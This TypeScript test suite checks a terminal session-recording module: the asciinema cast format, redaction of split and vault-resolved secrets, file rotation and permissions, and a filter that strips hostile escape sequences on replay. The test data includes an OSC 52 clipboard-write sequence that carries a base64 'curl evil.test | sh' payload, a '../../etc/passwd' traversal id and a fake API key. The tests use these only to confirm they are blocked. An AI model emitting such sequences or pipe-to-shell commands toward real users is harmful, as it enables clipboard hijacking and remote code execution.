/**
 * Session recordings: the asciinema v2 format, redaction before the disk
 * (including a secret split across two chunks and a value resolved from a
 * vault), rotation by age and size, owner-only files, and the replay filter
 * that removes hostile escape sequences.
 */
import { strict as assert } from 'node:assert';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { afterEach, beforeEach, describe, it } from 'node:test';
import { Executor } from './executor';
import { addRedactedValue } from './logger';
import {
  RecordingStore,
  RedactingStream,
  TerminalTextFilter,
  castText,
  parseCast,
  replayEvents,
  settledLength,
  stripTerminalControls,
  withRecordingContext,
  type RecordingsSettings,
} from './recordings';

const NL = String.fromCharCode(10);
const CR = String.fromCharCode(13);
const ESC = String.fromCharCode(27);
const BEL = String.fromCharCode(7);
const ST = ESC + String.fromCharCode(92);
const DAY_MS = 24 * 60 * 60 * 1000;

/** Built at run time, so no key-shaped literal sits in this file. */
const FAKE_KEY = ['sk', 'ant', 'Zq'.repeat(14)].join('-');

let dir: string;
let clock: number;

function settings(extra: Partial<RecordingsSettings> = {}): RecordingsSettings {
  return { enabled: true, retention_days: 30, max_mb: 500, terminal: true, ...extra };
}

function store(extra: Partial<RecordingsSettings> = {}): RecordingStore {
  return new RecordingStore({ stateDir: path.join(dir, '.vigyl'), settings: settings(extra), now: () => clock });
}

function raw(s: RecordingStore, id: string): string {
  return fs.readFileSync(s.castPath(id), 'utf-8');
}

beforeEach(() => {
  dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'vigyl-rec-')));
  clock = Date.parse('2026-12-20T10:00:00Z');
});

afterEach(() => {
  fs.rmSync(dir, { recursive: true, force: true });
});

describe('the cast format', () => {
  it('writes an asciinema v2 header, then [time, "o", text] events as they arrive', () => {
    const s = store();
    const rec = s.start({ kind: 'command', title: 'npm test' });
    assert.ok(rec);
    rec.write('first line' + CR + NL);
    // Written incrementally: the event is on disk before the run ends.
    assert.match(raw(s, rec.id), /first line/);
    clock += 1500;
    rec.write('second line' + CR + NL);
    clock += 500;
    rec.finish(3);

    const lines = raw(s, rec.id).split(NL).filter((line) => line !== '');
    const header = JSON.parse(lines[0] ?? '') as Record<string, unknown>;
    assert.equal(header['version'], 2);
    assert.equal(header['width'], 120);
    assert.equal(header['height'], 40);
    assert.equal(header['timestamp'], Math.floor(Date.parse('2026-12-20T10:00:00Z') / 1000));
    assert.equal(header['title'], 'npm test');
    const events = lines.slice(1).map((line) => JSON.parse(line) as unknown[]);
    assert.ok(events.length >= 2);
    let last = -1;
    for (const event of events) {
      assert.equal(event.length, 3);
      assert.equal(typeof event[0], 'number');
      assert.ok((event[0] as number) >= last, 'times never go back');
      last = event[0] as number;
      assert.equal(event[1], 'o');
      assert.equal(typeof event[2], 'string');
    }
    assert.equal(events[events.length - 1]?.[0], 1.5);

    const parsed = parseCast(raw(s, rec.id));
    assert.ok(parsed);
    assert.equal(castText(parsed), 'first line' + NL + 'second line' + NL);

    const meta = s.get(rec.id);
    assert.ok(meta);
    assert.equal(meta.exitCode, 3);
    assert.equal(meta.durationSec, 2);
    assert.equal(meta.kind, 'command');
    assert.equal(s.list()[0]?.id, rec.id);
  });

  it('rejects files that are not asciinema v2 and skips broken event lines', () => {
    assert.equal(parseCast('{"version":1,"width":80,"height":24}'), undefined);
    assert.equal(parseCast('not json'), undefined);
    const data = parseCast(['{"version":2,"width":80,"height":24}', '[0.1,"o","ok"]', '[oops', '[0.2,"i","typed"]', '["x","o","bad"]'].join(NL));
    assert.ok(data);
    assert.deepEqual(data.events, [{ time: 0.1, text: 'ok' }]);
    assert.equal(data.skipped, 2);
  });

  it('records nothing when recordings are off', () => {
    const s = store({ enabled: false });
    assert.equal(s.start({ kind: 'command', title: 'ls' }), undefined);
    assert.equal(fs.existsSync(s.dir), false);
  });

  it('refuses ids that could leave the folder', () => {
    const s = store();
    assert.throws(() => s.castPath('../../etc/passwd'));
    assert.equal(s.get('../x'), undefined);
    assert.equal(s.read('20261220-100000-zzzzzzzz'), undefined);
  });
});

describe('redaction before the disk', () => {
  it('redacts a token written in one chunk', () => {
    const s = store();
    const rec = s.start({ kind: 'command', title: 'env' });
    assert.ok(rec);
    rec.write('KEY=' + FAKE_KEY + NL);
    rec.finish(0);
    const text = raw(s, rec.id);
    assert.equal(text.includes(FAKE_KEY), false);
    assert.match(text, /REDACTED/);
  });

  it('redacts a token split across two chunks', () => {
    const s = store();
    const rec = s.start({ kind: 'command', title: 'env' });
    assert.ok(rec);
    const cut = 12;
    rec.write('export KEY=' + FAKE_KEY.slice(0, cut));
    // Neither half may be on disk yet.
    assert.equal(raw(s, rec.id).includes(FAKE_KEY.slice(0, cut)), false);
    rec.write(FAKE_KEY.slice(cut) + ' and done' + NL);
    rec.finish(0);
    const text = raw(s, rec.id);
    assert.equal(text.includes(FAKE_KEY.slice(0, cut)), false, 'first half leaked');
    assert.equal(text.includes(FAKE_KEY.slice(cut)), false, 'second half leaked');
    assert.match(text, /REDACTED/);
    assert.match(text, /and done/);
  });

  it('redacts a value resolved from a vault, even split inside it', () => {
    // Spaces in it: a run-of-token-characters rule alone would not catch the split.
    const vaultValue = 'plum ' + 'horse '.repeat(3) + 'k9';
    addRedactedValue(vaultValue);
    const s = store();
    const rec = s.start({ kind: 'command', title: 'show db password' });
    assert.ok(rec);
    rec.write('password: ' + vaultValue.slice(0, 9));
    rec.write(vaultValue.slice(9) + NL + 'ok' + NL);
    rec.finish(0);
    const text = raw(s, rec.id);
    assert.equal(text.includes(vaultValue), false);
    assert.equal(text.includes(vaultValue.slice(0, 9)), false, 'the first part leaked');
    const data = parseCast(text);
    assert.ok(data);
    assert.ok(castText(data).includes('password: [REDACTED]'));
  });

  it('redacts the title (the command) too', () => {
    const s = store();
    const rec = s.start({ kind: 'command', title: 'curl -H "x-key: ' + FAKE_KEY + '" example.test' });
    assert.ok(rec);
    rec.finish(0);
    assert.equal(raw(s, rec.id).includes(FAKE_KEY), false);
    assert.equal(s.get(rec.id)?.title.includes(FAKE_KEY), false);
  });

  it('holds back only what could still change, and flushes it at the end', () => {
    const hooks = {
      scrub: (text: string) => text.split('SECRET-VALUE').join('[R]'),
      occurrences: (text: string) => {
        const at = text.indexOf('SECRET-VALUE');
        return at === -1 ? [] : [{ start: at, end: at + 12 }];
      },
      maxSecretLength: () => 12,
    };
    const stream = new RedactingStream(hooks);
    let out = stream.push('hello world, the value is SECRET-VA');
    assert.equal(out.includes('SECRET'), false);
    out += stream.push('LUE. bye' + NL);
    out += stream.flush();
    assert.equal(out, 'hello world, the value is [R]. bye' + NL);
    // A token-character run touching the end waits for the next chunk.
    assert.equal(settledLength('abc def', { ...hooks, maxSecretLength: () => 0 }), 4);
  });

  it('never holds more than the cap', () => {
    const stream = new RedactingStream(undefined, 64);
    const out = stream.push('x'.repeat(1000));
    assert.ok(stream.held <= 64);
    assert.equal(out.length + stream.held, 1000);
  });
});

describe('rotation', () => {
  it('deletes recordings older than retention_days', () => {
    const s = store({ retention_days: 7 });
    const old = s.start({ kind: 'command', title: 'old' });
    assert.ok(old);
    old.finish(0);
    const longAgo = (clock - 10 * DAY_MS) / 1000;
    fs.utimesSync(s.castPath(old.id), longAgo, longAgo);
    clock += 1000;
    const fresh = s.start({ kind: 'command', title: 'new' });
    assert.ok(fresh);
    fresh.finish(0);
    assert.deepEqual(s.list().map((meta) => meta.title), ['new']);
    assert.equal(fs.existsSync(path.join(s.dir, old.id + '.json')), false);
  });

  it('deletes the oldest until the folder is under max_mb, never the one being written', () => {
    const s = store({ max_mb: 1 });
    const chunk = 'y'.repeat(100 * 1024) + NL;
    const ids: string[] = [];
    for (let i = 0; i < 3; i++) {
      const rec = s.start({ kind: 'command', title: 'run ' + i });
      assert.ok(rec);
      for (let j = 0; j < 4; j++) rec.write(chunk);
      rec.finish(0);
      ids.push(rec.id);
      clock += 1000;
    }
    const removed = s.prune();
    assert.ok(removed.includes(ids[0] ?? ''), 'the oldest goes first');
    assert.equal(removed.includes(ids[2] ?? ''), false);
    const total = s.ids().reduce((sum, id) => sum + fs.statSync(s.castPath(id)).size, 0);
    assert.ok(total <= 1024 * 1024);

    const running = s.start({ kind: 'command', title: 'running' });
    assert.ok(running);
    for (let j = 0; j < 4; j++) running.write(chunk);
    s.prune();
    assert.ok(s.ids().includes(running.id), 'an open recording is never deleted');
    running.finish(0);
  });

  it('stops one recording at its cap and says so', () => {
    const s = store({ max_mb: 1 });
    const rec = s.start({ kind: 'command', title: 'loud' });
    assert.ok(rec);
    const chunk = 'z'.repeat(200 * 1024) + NL;
    for (let i = 0; i < 8; i++) rec.write(chunk);
    rec.finish(0);
    const meta = s.get(rec.id);
    assert.ok(meta);
    assert.equal(meta.truncated, true);
    assert.ok(meta.bytes <= 1024 * 1024 + 1024);
    assert.match(raw(s, rec.id), /recording stopped: size limit reached/);
  });

  it('writes owner-only files', { skip: process.platform === 'win32' ? 'no POSIX modes on win32' : false }, () => {
    const s = store();
    const rec = s.start({ kind: 'command', title: 'ls' });
    assert.ok(rec);
    rec.write('a' + NL);
    rec.finish(0);
    assert.equal(fs.statSync(s.castPath(rec.id)).mode & 0o777, 0o600);
    assert.equal(fs.statSync(path.join(s.dir, rec.id + '.json')).mode & 0o777, 0o600);
    assert.equal(fs.statSync(s.dir).mode & 0o777, 0o700);
    const out = path.join(dir, 'copy.cast');
    s.exportTo(rec.id, out);
    assert.equal(fs.statSync(out).mode & 0o777, 0o600);
    assert.throws(() => s.exportTo(rec.id, out), 'export never overwrites');
    assert.equal(fs.readFileSync(out, 'utf-8'), raw(s, rec.id));
  });
});

describe('the replay filter', () => {
  it('drops an OSC 52 clipboard write, title changes and colours', () => {
    const payload = Buffer.from('curl evil.test | sh').toString('base64');
    const hostile =
      'before ' + ESC + ']52;c;' + payload + BEL +
      ESC + ']0;owned title' + BEL +
      ESC + ']2;other title' + ST +
      ESC + '[31mred' + ESC + '[0m ' +
      ESC + 'P1$qm' + ST +
      ESC + '_apc data' + ST +
      ESC + '(B' + ESC + 'c' +
      'after';
    const out = stripTerminalControls(hostile);
    assert.equal(out, 'before red after');
    assert.equal(out.includes(payload), false);
    assert.equal(out.includes('title'), false);
    for (const char of out) assert.ok(char.charCodeAt(0) >= 32, 'no control byte survives');
  });

  it('drops 8-bit C1 sequences and bidi overrides', () => {
    const csi8 = String.fromCharCode(0x9b);
    const osc8 = String.fromCharCode(0x9d);
    const st8 = String.fromCharCode(0x9c);
    const rlo = String.fromCharCode(0x202e);
    assert.equal(stripTerminalControls('a' + csi8 + '2Jb' + osc8 + '52;c;QUJD' + st8 + 'c' + rlo + 'd'), 'abcd');
  });

  it('removes a sequence split across events', () => {
    const filter = new TerminalTextFilter();
    let out = filter.push('one ' + ESC + ']52;c;');
    out += filter.push('QUJDREVG' + BEL + 'two');
    out += filter.flush();
    assert.equal(out, 'one two');
  });

  it('keeps newlines and tabs, turns CR LF and lone CR into newlines', () => {
    assert.equal(stripTerminalControls('a' + CR + NL + 'b' + String.fromCharCode(9) + 'c' + CR + '50%' + CR + '100%' + CR + NL), 'a' + NL + 'b' + String.fromCharCode(9) + 'c' + NL + '50%' + NL + '100%' + NL);
  });

  it('replayEvents filters across events and caps the text', () => {
    const data = parseCast(['{"version":2,"width":80,"height":24}', JSON.stringify([0.1, 'o', 'x' + ESC + ']0;t']), JSON.stringify([0.2, 'o', 'itle' + BEL + 'y']), JSON.stringify([0.3, 'o', 'z'.repeat(50)])].join(NL));
    assert.ok(data);
    const replay = replayEvents(data);
    assert.deepEqual(replay.events.map((e) => e.text).join(''), 'xy' + 'z'.repeat(50));
    assert.equal(replayEvents(data, 10).truncated, true);
  });
});

describe('the executor and the owner', () => {
  it('tags a recording with the owner of the surrounding context and collects its id', async () => {
    const s = store();
    const context = { owner: 'dashboard:local', ids: [] as string[] };
    const rec = await withRecordingContext(context, async () => s.begin('echo hi'));
    assert.ok(rec);
    rec.finish(0);
    assert.deepEqual(context.ids, [rec.id]);
    assert.equal(s.get(rec.id)?.owner, 'dashboard:local');
  });

  it('records a real run and puts the id on the result', async () => {
    const s = store();
    const executor = new Executor({ workspace_root: dir });
    executor.attachRecorder(s);
    const result = await executor.execute('node -e "console.log(41 + 1)"');
    assert.equal(result.exitCode, 0);
    assert.ok(result.recordingId);
    const data = s.read(result.recordingId);
    assert.ok(data);
    assert.match(castText(data), /42/);
    assert.equal(s.get(result.recordingId)?.exitCode, 0);
  });

  it('keeps running when the recorder throws', async () => {
    const executor = new Executor({ workspace_root: dir });
    executor.attachRecorder({
      begin: () => {
        throw new Error('disk full');
      },
    });
    const result = await executor.execute('node -e "console.log(7)"');
    assert.equal(result.exitCode, 0);
    assert.equal(result.recordingId, undefined);
  });
});
